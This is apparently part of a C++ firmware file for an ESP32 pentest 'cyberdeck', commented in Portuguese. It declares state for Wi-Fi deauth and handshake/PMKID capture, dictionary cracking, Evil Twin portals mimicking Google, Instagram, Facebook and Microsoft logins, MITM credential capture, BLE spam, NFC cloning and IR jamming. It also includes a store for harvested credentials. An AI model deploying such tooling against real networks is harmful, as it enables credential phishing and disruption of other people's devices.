// Sistema do cyberdeck: tela inicial, redes (Wi-Fi e Bluetooth LE), NFC, Infravermelho e Ajustes.
// Regras de interface: o botao responde na hora em que o dedo encosta, a acao sai
// ao soltar (arrastar para fora cancela) e trocar de tela nao tem animacao. O visual
// vem da previa aprovada em ../previa.
#include <algorithm>
#include <vector>
#include <errno.h>
#include <stdarg.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_wifi_netif.h>
#include <esp_private/wifi.h>
#include <esp_netif.h>
#include <lwip/sockets.h>
#include <sys/select.h>
#include <fcntl.h>
#include <BLE.h>
#include <advertising/BLEAdvertising.h>
#include <advertising/BLEAdvertisementData.h>
#include <host/ble_gap.h>   // NimBLE C: scan legado direto (o caminho da lib nao pede nome neste controlador)
#include <DNSServer.h>
#include <SD.h>
#include <sd_diskio.h>
#include <Wire.h>
#include <Preferences.h>
#include <driver/rmt_rx.h>
#include <driver/rmt_tx.h>
#include <driver/gpio.h>
#include <hal/gpio_ll.h>
#include <esp_rtc_time.h>
#include <esp_sleep.h>
#include "toque.h"
#include "ui.h"
#include "atualiza_wifi.h"   // OTA/Monitor por WiFi e eventos ao vivo (reaproveita Update.*)
#include "olho_sprites.h"
#include "portal_parse.h"   // contemCi/hexPortal/decodificaUrl/campoDoCorpo/senhaValida (puras, testadas em test/test_portal_parse)
#include "credencial_store.h"
#include "eventos.h"
#include "navegacao.h"
#include "portal_gerado.h"
#include "nfc_parse.h"       // quadros do PN532 e tipo do cartao (puras, testadas em test/test_nfc_parse)
#include "ndef.h"            // NDEF texto/URI puro, testado em test/test_ndef
#include "ir_nec.h"          // decoder NEC puro, testado em test/test_ir_nec
#include "ir_tv.h"
#include "ir_store.h"
#include "nfc_store.h"
#include "ble_fastpair.h"    // payload Fast Pair puro, testado em test/test_ble_fastpair
#include "wifi_ataques.h"    // deauth, beacon, probe e EAPOL puros (testes nativos)
#include "recon.h"          // portas, HTTP e mDNS puros do reconhecimento (testes nativos)
#include "wifi_mac.h"
#include "wifi_reconexao.h"
#include "bateria.h"
#include "energia.h"
#include "rede_mitm.h"
#include "rede_textos.h"
#include "ble_spam.h"        // anuncios BLE de varias marcas (testes nativos)
#include "ble_scan.h"
#include "nfc_ataques.h"     // target mode, APDU e Ultralight/NTAG puros
#include "ntag_write.h"      // NDEF URI/TLV para gravar NTAG (testes nativos)
#include "nfc_darkside.h"    // paridade raw e candidatos (puras, testadas em test/test_nfc_darkside)
#include "crapto1.h"
using namespace ui;
SET_LOOP_TASK_STACK_SIZE(16384);
extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) { return 0; }
extern "C" ssize_t lwip_send(int s, const void *dataptr, size_t size, int flags);   // <lwip/sockets.h> conflita com INADDR_NONE do IPAddress.h
#ifndef MSG_DONTWAIT
#define MSG_DONTWAIT 0x08
#endif
#define VERSAO "1.24.1"

enum Tela { INICIO, WIFI_MODULOS, WIFI, WIFI_DETALHE, EVIL_AP, TEMA_AP, EVIL_DIRETO, SSID_ESCOLHA, PAINEL_ESCOLHA, CREDENCIAIS, CRED_DETALHE, NFC, IR, AJUSTES, TOQUE, BT_SCAN, BT_DETALHE, NFC_ESCANEA, NFC_CONFIRMA, NFC_ALVO, NFC_FIM, BT_SPAM, NFC_MODULOS, PENDRIVE, PEN_DETALHE, PEN_TEXTO, PEN_IMAGEM, BT_MODULOS, IR_DETALHE, IR_MODULOS, IR_APRENDER, IR_JAMMER, IR_TVGONE, WIFI_ATAQUES, WIFI_ATQ_DISRUPCAO, WIFI_ATQ_OBSERVA, WIFI_ATQ_CAPTURA, WIFI_PMKID, WIFI_DICIONARIO, WIFI_DEAUTH, WIFI_BEACON, WIFI_PROBES, WIFI_HANDSHAKE, BT_SPAM_MARCAS, NFC_EMULA, NFC_GRAVA, OTA_WIFI, MONITOR, WIFI_CONECTA, WIFI_TECLADO, NFC_DADOS, NFC_VCARD, NFC_UID, REDE_MODULOS, BT_ATAQUES, NFC_LER, NFC_CRIAR, NFC_ATAQUES, IR_ATAQUES, IR_DESCOBRE, PEN_HTML, JOGO_21, REDE_MITM, REDE_MITM_ATIVO, REDE_RECON, BATERIA, JOGO_MILHAO, JOGOS, REDE_LEITURA, REDE_ATAQUES, REDE_SERVICOS, REDE_SERVICOS_LISTA, REDE_SERVICOS_DET, REDE_ALVO, REDE_HTTP, REDE_MONITOR, REDE_DISRUPTIVOS, REDE_CAPTURAS, REDE_CAPTURA_LISTA, REDE_CAPTURA_DET, WIFI_SALVAS, EVENTOS, EVENTO_DET, CALIBRAR, ENERGIA };
struct Botao { Ret r; int id; };
enum { B_TECLA = 1500 };
enum { B_VOLTA = 100, B_ATUALIZA, B_MAIS, B_MENOS, B_SCANNER, B_EVIL_AP, B_AP_INICIA, B_FILTRO, B_CLONA, B_DEAUTH, B_PORTAL_TEMA,
       B_CREDENCIAS, B_SSID_ESCOLHE, B_PAINEL_ESCOLHE, B_DIRETO_USAR, B_BLUETOOTH, B_NFC_ESCANEA, B_NFC_CLONAR, B_NFC_CANCELAR, B_NFC_OK, B_BT_SPAM, B_NFC_CLASSIC, B_NFC_NTAG, B_NFC_DARKSIDE, B_NFC_CLONE, B_IR_ENVIA, B_ABRE_ARQUIVO, B_IMPORTA_NFC,
       B_BT_ESCANEA, B_CRED_APAGA, B_CRED_APAGA_OK, B_CRED_CANCELA, B_NFC_APAGA, B_NFC_APAGA_OK, B_IR_APAGA, B_IR_APAGA_OK, B_IR_CANCELA,
       B_IR_APRENDE, B_IR_SALVOS, B_IR_JAMMER, B_IR_TVGONE,
       B_WIFI_ATAQUES, B_WIFI_DEAUTH, B_WIFI_BEACON, B_WIFI_PROBES, B_WIFI_HANDSHAKE, B_WIFI_INICIA, B_BT_SPAM_MARCAS,
       B_NFC_EMULA, B_NFC_EMULA_TROCA, B_NFC_GRAVA, B_NFC_DADOS, B_NFC_NTAG_URL, B_NFC_NTAG_TEXTO, B_NFC_NTAG_VCARD, B_NFC_NTAG_CAMPO, B_NFC_NTAG_GRAVA, B_NFC_VCARD_NOME, B_NFC_VCARD_TEL, B_NFC_VCARD_EMAIL, B_NFC_VCARD_GRAVA, B_NFC_UID, B_NFC_UID_CAMPO, B_NFC_UID_LIMPA, B_NFC_UID_GRAVA, B_NFC_EXPORTA, B_RENOMEAR, B_OTA_WIFI, B_MONITOR, B_CONECTA, B_CONECTA_INICIA, B_CAMPO_SSID, B_CAMPO_SENHA,
       B_MITM_ABRE, B_MITM_ALVO, B_MITM_DOMINIO, B_MITM_IP, B_MITM_INICIA, B_MITM_CONFIRMA, B_MITM_CANCELA, B_MITM_PARA,
       B_RECON_ABRE, B_RECON_INICIA, B_LEITURA_ABRE, B_LATENCIA, B_LAT_MEDE, B_MONITOR_PARA, B_ATAQUES_REDE,
       B_BATERIA, B_BAT_INICIA, B_BAT_VALIDA, B_BAT_DESCARTA,
       B_TECLA_MODO, B_TECLA_ESPACO, B_TECLA_APAGA, B_TECLA_OK,
       B_WIFI_MENU, B_BT_ATAQUES, B_NFC_LER, B_NFC_CRIAR, B_NFC_ATAQUES,
       B_IR_ATAQUES, B_IR_DESCOBRE, B_IR_DESCOBRE_CAMPO, B_IR_DESCOBRE_INICIA, B_ABRE_HTML,
       B_REDE = 206, B_TEMA_ITEM = 300, B_SSID_ITEM = 400, B_PAINEL_ITEM = 500, B_CRED_ITEM = 600, B_BT_ITEM = 700, B_NFC_ITEM = 800, B_PEN_ITEM = 900, B_IR_ITEM = 1000 };
static_assert(B_REDE > B_ABRE_HTML && B_REDE + 2 < B_TEMA_ITEM, "colisao entre botoes e itens de rede");
enum { B_SERVICOS_ABRE = 1200, B_SERVICOS_SSDP, B_SERVICOS_MDNS, B_SERVICOS_BANNERS, B_SERVICOS_SNMP, B_SERVICOS_MQTT,
       B_SERVICOS_INICIA, B_HTTP_ABRE, B_HTTP_INICIA, B_MONITOR_ABRE, B_MONITOR_INICIA, B_DISRUPT_ABRE, B_MITM_CONFIG, B_PEN_TESTE, B_CAPTURAS_ABRE, B_CAPTURA_RECARREGA, B_WIFI_SALVAS, B_MITM_DADOS, B_OTA_PARA = 1218, B_CAPTURA_ALVO, B_CAPTURA_PASSIVA, B_SENHA_MOSTRA, B_EVENTOS, B_EVENTO_PAUSA, B_EVENTO_FILTRO, B_CALIBRAR, B_CAL_PADRAO, B_CAL_VIVO, B_CAL_SALVA, B_CAL_REPETIR, B_HOME_REDE, B_CAL_DESCARTA, B_CAL_CANCELA, B_CAL_RESTAURA_OK, B_ENERGIA, B_ENERGIA_DESLIGA, B_ENERGIA_CONFIRMA, B_ENERGIA_CANCELA,
       B_SERVICO_ITEM = 1240, B_ALVO_ITEM = 1260, B_CAPTURA_ITEM = 1280, B_CAPTURA_REGISTRO = 1300, B_SALVA_ITEM = 1320, B_EVENTO_ITEM = 1340 };
static_assert(B_OTA_PARA > B_MITM_DADOS && B_OTA_PARA < B_SERVICO_ITEM, "B_OTA_PARA fora dos intervalos de itens");
static_assert(B_SENHA_MOSTRA > B_CAPTURA_PASSIVA && B_SENHA_MOSTRA < B_SERVICO_ITEM, "B_SENHA_MOSTRA colide com itens");
static_assert(B_EVENTO_ITEM > B_SALVA_ITEM && B_EVENTO_ITEM < B_TECLA, "B_EVENTO_ITEM colide com itens ou teclado");
enum { B_WIFI_ATQ_DISRUPCAO = 1400, B_WIFI_ATQ_OBSERVA, B_WIFI_ATQ_CAPTURA, B_WIFI_PMKID, B_WIFI_DICIONARIO, B_DIC_INICIA, B_DIC_MOSTRA };
static_assert(B_DIC_MOSTRA < B_TECLA, "botoes das categorias colidem com teclado");
static_assert(B_ENERGIA_CANCELA > B_CAL_RESTAURA_OK && B_ENERGIA_CANCELA < B_SERVICO_ITEM, "botoes de Energia fora do intervalo");
static Tela atual = INICIO;
static std::vector<Botao> botoes;
static int apertado = -1;
static int foco = 0;              // item em foco para os botoes fisicos NEXT (IO41) / OK (IO40)
static bool usouBotao = false;    // so mostra o realce de foco depois do 1o uso dos botoes fisicos
static uint32_t ultInteracao = 0; // ultimo toque/botao, para o modo descanso
static bool descansando = false, descansoConectado = false, descansoWifiEconomia = false;
static bool entradaAteSoltar = false, energiaConfirma = false;
static const uint32_t MS_DESCANSO = 60000;   // 60 s parado na tela inicial -> descansa
static uint32_t recordeS = 0;    // maior tempo ligado ja observado (NVS), em segundos
static uint32_t ciclos = 0;      // numero de boots; nao representa descargas completas
static bat::Calibracao batCal;
static uint32_t batMediaS = 0, batUltimaS = 0, batInicioS = 0, batBaseS = 0;
static uint64_t batRtcInicioUs = 0;
static bool batAtivo = false, batPendente = false;
static int csvDiag = -2;         // diag do log no pendrive: -2 nunca tentou, 0 ok, 1xx prepara, 2xx pasta, 3xx escrita
static const Ret CABECA = {0, 0, 284, 46}, CORPO = {0, 46, 320, 194}, TOPO = {0, 0, 320, 132}, RADAR = {0, 46, 320, 194};
static int tqx = -1, tqy = -1;
static Tela leituraVolta = WIFI_MODULOS;
static Tela redeLeituraVolta = WIFI_CONECTA;
static Tela conexaoVolta = WIFI_MODULOS;
static uint32_t latToqueAquis = 0, latDestaque = 0, latExec = 0, latPinta = 0, latEnvio = 0, latPintaTela = 0, latEnvioTela = 0, latTroca = 0, latBotao = 0;
static eventos::Buffer eventosBuffer;
static uint8_t eventosFiltro = eventos::TODOS;
static bool eventosPausado = false;
static uint32_t eventosPausaSeq = 0, eventosUltDesenho = 0, eventoDetSeq = 0;
static Tela eventosVolta = INICIO;
static uint8_t eventosVoltaPagina = 0, eventosVoltaFoco = 0;
static nav::Pilha<6> navPilha;
static bool navRestaurando = false, navegandoFisico = false;
static void eventoLog(const char *fmt, ...) {
  char texto[eventos::TEXTO]; va_list ap; va_start(ap, fmt); vsnprintf(texto, sizeof texto, fmt, ap); va_end(ap);
  Serial.println(texto); eventos::adiciona(eventosBuffer, millis(), texto);
}

enum SegRede : uint8_t { SEG_ABERTA, SEG_WEP, SEG_WPA, SEG_WPA2, SEG_WPA3, SEG_WPA23, SEG_WPA12, SEG_EMPRESA, SEG_OUTRA };
struct Rede { String nome; int sinal; bool fechada; uint8_t bssid[6]; uint8_t canal; uint8_t seg = SEG_ABERTA; bool wps = false; };
static std::vector<Rede> redes;
static bool procurando = false, falhou = false, demo = false; static uint32_t redesIni = 0;
static uint8_t filtroRedes = 0;                        // 0 todas, 1 abertas, 2 com WPS, 3 WPA3
static uint8_t segPorAuth(int auth, bool &fechada) {
  fechada = auth != WIFI_AUTH_OPEN;
  switch (auth) {
    case WIFI_AUTH_OPEN: return SEG_ABERTA;
    case WIFI_AUTH_WEP: return SEG_WEP;
    case WIFI_AUTH_WPA_PSK: return SEG_WPA;
    case WIFI_AUTH_WPA2_PSK: return SEG_WPA2;
    case WIFI_AUTH_WPA_WPA2_PSK: return SEG_WPA12;
    case WIFI_AUTH_WPA3_PSK: return SEG_WPA3;
    case WIFI_AUTH_WPA2_WPA3_PSK: return SEG_WPA23;
    case WIFI_AUTH_ENTERPRISE: case WIFI_AUTH_WPA3_ENT_192:
    case WIFI_AUTH_WPA3_ENTERPRISE: case WIFI_AUTH_WPA2_WPA3_ENTERPRISE:
    case WIFI_AUTH_WPA_ENTERPRISE: return SEG_EMPRESA;
    default: return SEG_OUTRA;
  }
}
static const char *rotuloSeg(uint8_t seg) {
  switch (seg) {
    case SEG_ABERTA: return "aberta";
    case SEG_WEP: return "WEP";
    case SEG_WPA: return "WPA";
    case SEG_WPA2: return "WPA2";
    case SEG_WPA12: return "WPA/WPA2";
    case SEG_WPA3: return "WPA3";
    case SEG_WPA23: return "WPA2/3";
    case SEG_EMPRESA: return "Empresa";
    default: return "outra";
  }
}
static void procuraRedes();                            // fwd: inicia scan Wi-Fi (usado ao entrar na home)
static int pagina = 0; static const int POR_PAG = 3;    // paisagem: menos linhas cabem na altura
static int apCanal = 1;
static char apSsid[33] = "CyberDeck_Lab";
static bool apLigado = false, apFalhou = false, apMudou = false;
static uint32_t apAnimInicio = 0;
static int redeEscolhida = 0;
static uint8_t alvoBssid[6];
static bool alvoValido = false, apDeauth = false;
static uint32_t deauthProximo = 0, deauthTotal = 0;
static int deauthErro = 0;

// ---------- ataques Wi-Fi independentes (STA + injecao/promiscuo)
enum WifiAtaque : uint8_t { WA_NENHUM, WA_DEAUTH, WA_BEACON, WA_PROBES, WA_HANDSHAKE };
static WifiAtaque wifiAtaque = WA_NENHUM;
static bool wifiAtivo = false, deauthDireto = false;
static uint8_t wifiEscolha = 0;                        // 1 = deauth; 2 = captura WPA/WPS; 3 = PMKID ativo
static bool hsEscolhaModo = false;
static uint8_t wifiAlvoBssid[6], wifiAlvoCanal = 1; static bool wifiAlvoOk = false, wifiAlvoWps = false; static char wifiAlvoSsid[33] = "";
static uint8_t wifiAlvoSeg = SEG_ABERTA;
static int wifiAlvoSinal = -128;
static uint32_t hsInicio = 0; static bool hsSemWpsAviso = false;
static Tela wifiAtaqueVolta = WIFI_ATAQUES;
enum CapturaModo : uint8_t { CAPTURA_WPA, CAPTURA_PMKID };
static CapturaModo hsModo = CAPTURA_WPA;
static wifia::PmkidFluxo pmkidFluxo;
static uint8_t pmkidDummy[16], pmkidResposta[36];
static volatile uint8_t pmkidRespostaLen = 0;
static volatile bool pmkidRecebido = false;
static uint16_t pmkidSeq = 0;
static uint8_t wifiCanal = 1; static uint32_t wifiProx = 0, wifiTotal = 0, wifiCanalTroca = 0;
static char wifiUltSsid[33] = ""; static int wifiErro = 0;
enum { PROBE_MAX = 12 };
struct ProbeVisto { uint8_t mac[6]; char ssid[33]; uint32_t quando; };
static ProbeVisto probeVistos[PROBE_MAX]; static uint8_t probeQtd = 0; static uint32_t probeTotal = 0;
static portMUX_TYPE probeMux = portMUX_INITIALIZER_UNLOCKED;
static portMUX_TYPE hsMux = portMUX_INITIALIZER_UNLOCKED;
static wifia::ProgressoHandshake hsProg[wifia::PROGRESSO_CLIENTES];
static volatile uint8_t hsUltMsg = 0; static volatile uint32_t hsTotal = 0, hsWps = 0, hsDescartados = 0;
static wifia::ProgressoWps hsWpsProg[wifia::PROGRESSO_CLIENTES];
static uint16_t hsLogWpsMask = 0;
static volatile bool hsSujo = false;
static uint32_t hsProxSalva = 0;
static uint8_t hsLogMask = 0; static uint32_t hsLogWps = 0, hsLogDescartados = 0;
enum { HS_FILA = 8, HS_MAX_DADOS = wifia::EAPOL_MAX_DADOS };
struct HsCaptura { uint8_t sta[6], bssid[6], msg; bool pmkid; bool wps; uint8_t wpsMsg; uint8_t pmkidId[16]; uint16_t len; uint32_t quando; bool pcapOk; uint8_t dados[HS_MAX_DADOS]; };
static HsCaptura *hsFila = nullptr;                    // PSRAM: 8 capturas sem gastar RAM interna
static uint8_t hsFilaIni = 0, hsFilaN = 0; static uint32_t hsSalvos = 0;
static bool hsFalhaSalva = false;
static volatile uint16_t hsErroDados = 0; static bool hsErroDadosMostrado = false;
static volatile bool hsConcluido = false;
static uint8_t hsAutoDeauth = 0; static uint32_t hsAutoProx = 0, hsAutoFim = 0;
static char hsSsid[33] = "", hsPcapNome[80] = "";
static bool hsPcapAberto = false, hsPmkidSalvo = false, hsVerifSalvo = false;

enum DicUiEstado : uint8_t { DIC_PARADO, DIC_TESTANDO, DIC_ENCONTROU, DIC_ESGOTADO, DIC_ERRO };
struct DicSessao {
  wifia::VerifAlvo alvo;
  wifia::VerifTentativa tentativa;
  wifia::DicionarioCursor cursor;
  char texto[2400];
  uint8_t dados[4096];
  char senha[64];
  size_t dadosN = 0, dadosPos = 0, offset = 0, bytes = 0;
  bool fim = false;
};
static DicSessao *dic = nullptr;
static DicUiEstado dicEstado = DIC_PARADO;
static bool dicMostra = false;
static char dicFalha[80] = "";
static uint32_t dicUiProx = 0;

// ---------- conectar Wi-Fi (manual com teclado na tela ou senha capturada)
enum ConEstado : uint8_t { CON_PARADO, CON_CONECTANDO, CON_OK, CON_FALHOU };
static ConEstado conEstado = CON_PARADO;
static char conSsid[33] = "", conSenha[65] = "", conIp[16] = "";
static uint32_t conInicio = 0;
static bool conQueda = false;                        // conexao caiu: aguardando reconexao automatica
static uint32_t conProx = 0;
static wifiretry::Backoff conRetry;
static int conErro = 0;                              // 1 sem SSID, 2 rede ausente, 3 senha, 4 tempo, 5 MAC, 6 queda
enum MitmEstado : uint8_t { MITM_PARADO, MITM_RESOLVENDO, MITM_ATIVO, MITM_RESTAURANDO };
static MitmEstado mitmEstado = MITM_PARADO;
static uint8_t mitmEtapa = 0, mitmRestN = 0;
static uint32_t mitmRestProx = 0;
static bool mitmPosAtiva = false, mitmParadaPreparada = false;
static Tela mitmPosRestaurar = REDE_MITM;
static char mitmAlvoTxt[16] = "", mitmDominio[64] = "lab.test", mitmIpTxt[16] = "";
static bool mitmConfirma = false, mitmSujo = false, mitmTemAlvo = false, mitmTemGw = false;
static int mitmErro = 0;
static uint32_t mitmEnviados = 0, mitmDescartados = 0, mitmDns = 0, mitmDnsFalsos = 0, mitmHttp = 0, mitmCreds = 0;
static char mitmUltDns[64] = "", mitmUltHttp[100] = "";
static bool mitmResumoPend = false, mitmResumoMostra = false;
static char *mitmDnsBuf = nullptr, *mitmDnsPend = nullptr;
static uint16_t mitmDnsLen = 0, mitmDnsPendLen = 0;
static uint32_t mitmResumoProx = 0, mitmResumoTx = 0, mitmResumoDesc = 0, mitmResumoDns = 0, mitmResumoFalsos = 0, mitmResumoHttp = 0, mitmResumoCreds = 0;
static char mitmResumoAlvo[16] = "", mitmResumoDom[64] = "", mitmResumoErro[96] = "";
static bool wifiConectado() {
  if (WiFi.status() != WL_CONNECTED) return false;
  return conEstado == CON_OK || (otawifi::modoEstacao && otawifi::ip[0]);
}
static const char *wifiSsidAtual() {
  if (conEstado == CON_OK) return conSsid;
  if (otawifi::modoEstacao) return otawifi::estacaoSsid;
  return "";
}
static const char *wifiIpAtual() {
  if (conEstado == CON_OK) return conIp;
  if (otawifi::modoEstacao) return otawifi::ip;
  return "";
}
static bool redeConectada(const char *ssid) {
  return wifiConectado() && !strcmp(wifiSsidAtual(), ssid);
}
static void paraMitm(bool restaurar = true);
static const char *mitmErroTexto();
static void paraRecon(bool preservar = false);
static bool mitmSugereAlvo();
static bool reconRodando();
static uint8_t reconTotalHosts();
static uint8_t reconEstadoHome();
static void reconEncerra(bool concluido);
namespace redeserv { static void para(); static void descarta(); static void cuida(); static void cuidaSalva(); }
namespace redehttp { static void para(); static void descarta(); static void cuida(); static void cuidaSalva(); }
namespace redemon { static void para(); static void descarta(); static void cuida(); static void cuidaSalva(); }
static void desenhaRecon();
static void desenhaLeitura();
static void desenhaAtaquesRede();
static void desenhaServicos();
static void desenhaServicosLista();
static void desenhaServicoDetalhe();
static void desenhaAlvo();
static void desenhaHttp();
static void desenhaMonitorRede();
static void desenhaDisruptivos();
static void desenhaCapturas();
static void desenhaCapturaLista();
static void desenhaCapturaDetalhe();
static bool penEstaTravado();
namespace capturas { static void carrega(); static void libera(); }
static void desenhaLatencia();
static void desenhaEnergia();
static bool podeDesligarPreparado();
static void desligaPreparado();
static void rodapeCompacto(int pag, int total);
static void redesenha(Ret q);
static void paraConexao();
static void cuidaMitm();
static bool fluxoAlvosRede(Tela t);
static bool telaLog(Tela t);
static void vai(Tela t);
static char *tecAlvo = nullptr;                      // buffer do campo aberto no teclado
static size_t tecCap = 0;
static uint8_t tecModo = 0;                          // 0 minusculas, 1 maiusculas, 2 simbolos
static bool tecSenha = false, tecHex = false;
static const char *tecTitulo = "Digitar";            // titulo do cabecalho do teclado
static Tela tecVolta = WIFI_CONECTA;                 // tela que recebe o texto ao confirmar/voltar
static void tecAdiciona(char c) {
  if (!tecAlvo || !c) return;
  if (tecHex) {
    if (c >= 'a' && c <= 'f') c = (char)(c - 'a' + 'A');
    if (!((c >= '0' && c <= '9') || (c >= 'A' && c <= 'F'))) return;
  }
  size_t n = strlen(tecAlvo);
  if (n + 1 < tecCap) { tecAlvo[n] = c; tecAlvo[n + 1] = 0; }
}

// ---------- Bluetooth LE: scanner dos dispositivos por perto (pilha sobe so quando pede)
enum { BLE_MAX_DISP = 24 };
struct DispBle { uint8_t mac[6]; uint8_t tipo; int8_t sinal; bool conectavel; bool nomeLongo; uint16_t fabricante; char nome[32]; };
static DispBle bleDisp[BLE_MAX_DISP];                  // array fixo: nada de vector/alocacao no callback
static uint8_t bleQtd = 0;
static portMUX_TYPE bleMux = portMUX_INITIALIZER_UNLOCKED;
enum BleEstado { BLE_PARADO, BLE_INICIANDO, BLE_VARRANDO, BLE_FALHOU };
static volatile BleEstado bleEstado = BLE_PARADO;
static bool blePronto = false, btNovo = false;
static volatile bool bleFim = false;                    // DISC_COMPLETE chegou
static bool bleAtivo = true;                            // scan ativo pede o nome
static uint16_t bleIntMs = 150, bleJanMs = 150;         // janela continua: mais chance de resposta
static uint32_t bleInicio = 0;
static uint32_t bleDuracao = 5000;                    // BLEP no cabo muda pra testar
static uint16_t bleCbN = 0, bleCbNome = 0;             // diagnostico: pacotes x pacotes com nome
static bool bleDbg = false;                            // BLEDBG no cabo: loga cada pacote
static int btEscolhido = -1;
static int paginasBt() { return max(1, ((int)bleQtd + POR_PAG - 1) / POR_PAG); }
static const char *nomeFabricante(uint16_t id) {   // company identifiers mais comuns (Bluetooth SIG)
  switch (id) {
    case 0x004C: return "Apple";
    case 0x0006: return "Microsoft";
    case 0x0075: return "Samsung";
    case 0x00E0: return "Google";
    case 0x0059: return "Nordic";
    case 0x0046: return "Sony";
    case 0x000D: return "Texas Instr.";
    case 0x0087: return "Garmin";
    case 0x000A: return "CSR";
    case 0x000F: return "Broadcom";
    default: return nullptr;
  }
}

// ---------- receptor infravermelho KY-022 (IO39) via RMT
static rmt_channel_handle_t irCanal = nullptr;
static rmt_symbol_word_t irSimbolos[96];
static volatile size_t irN = 0; static volatile bool irPronto = false;
static bool irTem = false, irNec = false; static uint16_t irEndereco = 0; static uint8_t irComando = 0;
static int irNivel = -1; static uint32_t irTransicoes = 0, irTransMostra = 0, irTransTempo = 0;
enum SpamBleModo : uint8_t { SPAM_FASTPAIR, SPAM_MARCAS };
static SpamBleModo spamModo = SPAM_FASTPAIR;
static uint8_t spamAtual = 0;
static bool spamAtivo = false, spamFalha = false; static uint32_t spamInicio = 0, spamProxima = 0, spamTotal = 0;
static rmt_channel_handle_t irTxCanal = nullptr; static rmt_encoder_handle_t irTxEncoder = nullptr;
static rmt_symbol_word_t irTxSimbolos[irstore::MAX_RAW]; static volatile bool irTxFim = false; static bool irTxFalha = false;
static irstore::Captura irSalvos[irstore::MAX_CAPTURAS];
static uint8_t irQtd = 0; static int irSel = -1, irPorPag = 3;
static bool irCarregado = false, irApagando = false; static const char *irErro = "";
static bool irJammerAtivo = false, irJammerFalha = false; static uint32_t irJammerTotal = 0;
static bool irTvAtivo = false, irTvFalha = false; static uint8_t irTvIdx = 0, irTvRepeticao = 0, irTvUltimo = 0; static uint32_t irTvTotal = 0, irTvProxima = 0;
static bool irDescAtivo = false, irDescFalha = false;
static char irDescEnderecoTxt[5] = "0707"; static uint16_t irDescEndereco = 0x0707, irDescComando = 0;
static uint32_t irDescTotal = 0, irDescProxima = 0;

// ---------- cofre de credenciais: janela recente em RAM, historico completo no pendrive
enum { CRED_MAX = 16, FONTE_PORTAL = 0, FONTE_MANUAL = 1, FONTE_MITM = 2 };
using Credencial = credstore::Registro;
static Credencial credRing[CRED_MAX];
static uint8_t credPos = 0, credQtd = 0;            // credPos = proxima entrada a escrever
static bool credCarregado = false, credApagando = false;
static const char *credErro = "";
static char credLinhaPersist[credstore::LINHA_MAX];
static bool credPersiste(const Credencial &c);
static void credCarrega();
static int credIndice(const char *ssid) {           // mais nova que usa esse SSID (para o scanner)
  for (uint8_t k = 0; k < credQtd; k++) {
    uint8_t i = (credPos + CRED_MAX - 1 - k) % CRED_MAX;
    if (!strcmp(credRing[i].ssid, ssid)) return i;
  }
  return -1;
}
static int credIndiceExato(const char *ssid, const char *site, const char *usuario) {
  for (uint8_t k = 0; k < credQtd; k++) {
    uint8_t i = (credPos + CRED_MAX - 1 - k) % CRED_MAX;
    if (!strcmp(credRing[i].ssid, ssid) && !strcmp(credRing[i].site, site) && !strcmp(credRing[i].usuario, usuario)) return i;
  }
  return -1;
}
static const Credencial *credencialDo(const char *ssid) { int i = credIndice(ssid); return i < 0 ? nullptr : &credRing[i]; }
static int credIndicePorOrdem(int ordem) {          // 0 = mais nova
  if (ordem < 0 || ordem >= credQtd) return -1;
  return (credPos + CRED_MAX - 1 - ordem) % CRED_MAX;
}
static int guardaCredencialMemoria(const char *ssid, const char *usuario, const char *senha, const char *site, uint8_t fonte, uint32_t quando, bool salva) {
  int i = credIndiceExato(ssid, site, usuario);
  if (i < 0) { i = credPos; credPos = (credPos + 1) % CRED_MAX; if (credQtd < CRED_MAX) credQtd++; }
  Credencial &c = credRing[i];
  strncpy(c.ssid, ssid, sizeof c.ssid - 1); c.ssid[sizeof c.ssid - 1] = 0;
  strncpy(c.usuario, usuario, sizeof c.usuario - 1); c.usuario[sizeof c.usuario - 1] = 0;
  strncpy(c.senha, senha, sizeof c.senha - 1); c.senha[sizeof c.senha - 1] = 0;
  strncpy(c.site, site, sizeof c.site - 1); c.site[sizeof c.site - 1] = 0;
  c.quando = quando; c.fonte = fonte; c.salva = salva;
  return i;
}
static void guardaCredencial(const char *ssid, const char *usuario, const char *senha, const char *site, uint8_t fonte) {
  int i = guardaCredencialMemoria(ssid, usuario, senha, site, fonte, millis(), false);
  credRing[i].salva = credPersiste(credRing[i]);
}

// ---------- Evil Twin direto: SSIDs fixos + paineis sociais (independentes)
static const uint8_t PAINEL_CONTA_ESCOLHA = PAINEIS_SOCIAIS_N;   // tela de escolha das contas
static const uint8_t PAINEIS_TOTAL = PAINEIS_SOCIAIS_N + 1;
static uint8_t ssidFixo = 0, painelSocial = PAINEL_CONTA_ESCOLHA;
static bool evilDireto = false;
static const char *nomePainel(uint8_t i) { return i < PAINEIS_SOCIAIS_N ? PAINEIS_SOCIAIS[i].nome : "Escolha de conta"; }
static uint8_t painelDoMenu(uint8_t slot) {              // Google, Instagram, Facebook, Escolha, Microsoft
  return slot < 3 ? slot : slot == 3 ? PAINEL_CONTA_ESCOLHA : 3;
}
static Tela origemPainel = EVIL_DIRETO;
static int credEscolhida = -1;
static const int CRED_POR_PAG = 3;
static int paginasCred() { return max(1, ((int)credQtd + CRED_POR_PAG - 1) / CRED_POR_PAG); }
static const int SSID_POR_PAG = 6;
static int paginasSsid() { return max(1, ((int)SSIDS_FIXOS_N + SSID_POR_PAG - 1) / SSID_POR_PAG); }
static const int TEMA_POR_PAG = 6;
static int paginasTema() { return max(1, ((int)PORTAL_TEMAS_N + TEMA_POR_PAG - 1) / TEMA_POR_PAG); }

// ---------- portal cativo assincrono (sem bloquear o loop)
static DNSServer portalDns;
static WiFiServer portalHttp{80};
static bool portalRodando = false, portalTemaSujo = false, portalSucesso = false;
static const char *portalErro = "";
static uint8_t portalTema = 0;
static bool portalTemaAuto = true;
static const char *siteAtual() {
  if (!evilDireto) return PORTAL_TEMAS[portalTema].nome;
  return painelSocial < PAINEIS_SOCIAIS_N ? PAINEIS_SOCIAIS[painelSocial].nome : "Portal";
}
static uint32_t portalDesligaEm = 0;
static char portalCabecalho[PAINEIS_SOCIAIS_N][160], portalSplashCabecalho[160];
static uint16_t portalCabecalhoLen[PAINEIS_SOCIAIS_N], portalCorpoLen[PAINEIS_SOCIAIS_N];
static uint16_t portalSplashCabecalhoLen = 0, portalSplashLen = 0;
static uint32_t portalCorpoOff[PAINEIS_SOCIAIS_N];
static char *portalCorpo = nullptr, *portalSplash = nullptr;
static size_t portalCorpoCap = 0;
static const uint8_t PORTAL_MAX_SESSOES = 6;
